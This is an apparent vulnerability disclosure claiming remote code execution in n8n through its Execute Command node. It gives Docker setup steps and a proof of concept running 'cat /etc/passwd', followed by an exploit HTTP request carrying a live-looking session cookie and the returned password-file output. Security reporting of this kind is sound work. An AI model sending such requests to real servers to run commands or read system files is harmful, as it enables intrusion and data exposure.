# Title：n8n System has an RCE vulnerability 

## 1.summary

- Title：n8n System has an RCE vulnerability

- Vendor：n8n

- Product:n8n

- Affected Versions:all

- Vulnerability Type: RCE

## 2.Vulnerability Details

### 2.1Description

The **Execute Command component** of n8n is vulnerable to **Remote Code Execution (RCE)**. By constructing malicious commands, attackers can cause harms such as **sensitive information leakage** (e.g., reading sensitive data like system user accounts), **system takeover** (for Docker environments), and **lateral movement and proliferation** across networks.

### 2.2Proof of Concept (PoC)

- Step 1: Deploy the n8n system using Docker 

```docker volume create n8n_data```

 ```docker run -it --rm --name n8n -p 5678:5678 -v n8n_data:/home/node/.n8n```

 ```docker.n8n.io/n8nio/n8n ``` 

![1siginin](1siginin.png)

Step 2: After creating an account and logging in, click to create a workflow 

![2createworkflow](2createworkflow.png)

Step 3:   Add the **Execute Command** module.

![3command](3command.png)

Step 4:Enter the command `cat /etc/passwd` in the **Command** field, then click **Execute Step**. You will find that the command executes successfully.

![4exectue](4exectue.png)



### 2.3EXP

```
POST /rest/workflows/OjoxjTCD2CfVepTm/run HTTP/1.1
Host: yourseverip:port
Content-Length: 2046
push-ref: boye9f6rry
Accept-Language: en
Accept: application/json, text/plain, */*
browser-id: 6ab49d38-653b-4494-be2c-c69b7cba7427
Content-Type: application/json
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36
Origin: http://149.104.31.225:5678
Accept-Encoding: gzip, deflate
Cookie: rl_page_init_referrer=RudderEncrypt%3AU2FsdGVkX19OC1zMv0Nu9RAkWGAikWz6bmpbyZn9xTg%3D; rl_page_init_referring_domain=RudderEncrypt%3AU2FsdGVkX19Kfk8Upvc%2FxdbN8kOwgs1pT7xAKnxkIMc%3D; n8n-auth=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6ImY0ZDkzNjQwLTUxNzktNGNlOC05NTE0LWVlNmZmM2ZhNmUwMCIsImhhc2giOiJmSnpGTkdDT0NWIiwiYnJvd3NlcklkIjoiNjZ2TVk3TTVJT29OWDM2cWUyRGU1ZC9ORkNnVTBqVWVWMlVIQjdqblVYZz0iLCJ1c2VkTWZhIjpmYWxzZSwiaWF0IjoxNzYzMzg4MTMyLCJleHAiOjE3NjM5OTI5MzJ9.K85gerzZeWQhoUZ1kdNqUwCPr1dFbOEC5KkK1sHVTWk; rl_anonymous_id=RudderEncrypt%3AU2FsdGVkX1%2BljEy1M8NlMimg9dvMS0%2BsrVgkPxxCyE29eXR7y%2FAflaJA%2F%2FJgM6oswPdASpDiPygzfKkd0p8JQg%3D%3D; rl_user_id=RudderEncrypt%3AU2FsdGVkX189mangSjRIDYxhLgcW3xVXs2aNbZTdLQ24jxFtTWXKh4V7NY%2FoJFhS6Q2Xe%2ByZfCs3fJ6f53wBooMmcZEGKZh6LSeG34SinCnfdBPQgqZ7mChdXNlQWbuNNunpgG4T2W7CvMAGNqD0xm3EpNS2dqRTngBmvAJDSLA%3D; rl_trait=RudderEncrypt%3AU2FsdGVkX19izemcqYRi5U66Lk%2BVrlsb%2FvLj%2FCfI3xli3zLmKzvLfn5ZC6zOlqaKMxwfRuyNsy07SMLYaw0ii1kCFlM10kFh9hNMCnMO6KmY5Cn26%2FrAPwXOCX1azMJ2VuqXq85O1l1%2FnuMJaloYw1BMQrHd4tagPaWbcQPpdDE%3D; rl_session=RudderEncrypt%3AU2FsdGVkX1%2BhPGZcSdVSmyU0AKe8%2FFkmN0wp8M3XP7cisN7SfTNiMCjlu5fNs7B1Lmnlu%2Fz%2FeOAnwXGy%2BaKSNBMSd%2FeuYvmE4VIJWpGTAmuR%2B9rgh0L3Xt6%2FdLwGN9H8YjMDmh14WYELSQGA94dY%2Bg%3D%3D
Connection: close

{"workflowData":{"name":"My workflow 23","nodes":[{"parameters":{},"type":"n8n-nodes-base.manualTrigger","typeVersion":1,"position":[0,0],"id":"0a9f4051-f597-4fbf-9e8c-edf522ab73ed","name":"When clicking ‘Execute workflow’"},{"parameters":{"command":"cat /etc/passwd"},"type":"n8n-nodes-base.executeCommand","typeVersion":1,"position":[208,0],"id":"dd626fb1-eea9-4d82-a77b-90bf825c64c8","name":"Execute Command"}],"pinData":{},"connections":{"When clicking ‘Execute workflow’":{"main":[[{"node":"Execute Command","type":"main","index":0}]]}},"active":false,"settings":{"executionOrder":"v1"},"tags":[],"versionId":"75cf12ad-d7b7-43f1-9f2f-a0653f77d0c5","meta":{"templateCredsSetupCompleted":true},"id":"OjoxjTCD2CfVepTm"},"runData":{"When clicking ‘Execute workflow’":[{"startTime":1763397560091,"executionIndex":0,"source":[],"hints":[],"executionTime":2,"executionStatus":"success","data":{"main":[[{"json":{},"pairedItem":{"item":0}}]]}}],"Execute Command":[{"startTime":1763397560093,"executionIndex":1,"source":[{"previousNode":"When clicking ‘Execute workflow’"}],"hints":[],"executionTime":11,"executionStatus":"success","data":{"main":[[{"json":{"exitCode":0,"stderr":"","stdout":"root:x:0:0:root:/root:/bin/sh\nbin:x:1:1:bin:/bin:/sbin/nologin\ndaemon:x:2:2:daemon:/sbin:/sbin/nologin\nlp:x:4:7:lp:/var/spool/lpd:/sbin/nologin\nsync:x:5:0:sync:/sbin:/bin/sync\nshutdown:x:6:0:shutdown:/sbin:/sbin/shutdown\nhalt:x:7:0:halt:/sbin:/sbin/halt\nmail:x:8:12:mail:/var/mail:/sbin/nologin\nnews:x:9:13:news:/usr/lib/news:/sbin/nologin\nuucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin\ncron:x:16:16:cron:/var/spool/cron:/sbin/nologin\nftp:x:21:21::/var/lib/ftp:/sbin/nologin\nsshd:x:22:22:sshd:/dev/null:/sbin/nologin\ngames:x:35:35:games:/usr/games:/sbin/nologin\nntp:x:123:123:NTP:/var/empty:/sbin/nologin\nguest:x:405:100:guest:/dev/null:/sbin/nologin\nnobody:x:65534:65534:nobody:/:/sbin/nologin\nnode:x:1000:1000::/home/node:/bin/sh"},"pairedItem":{"item":0}}]]}}]},"startNodes":[],"destinationNode":"Execute Command"}
```



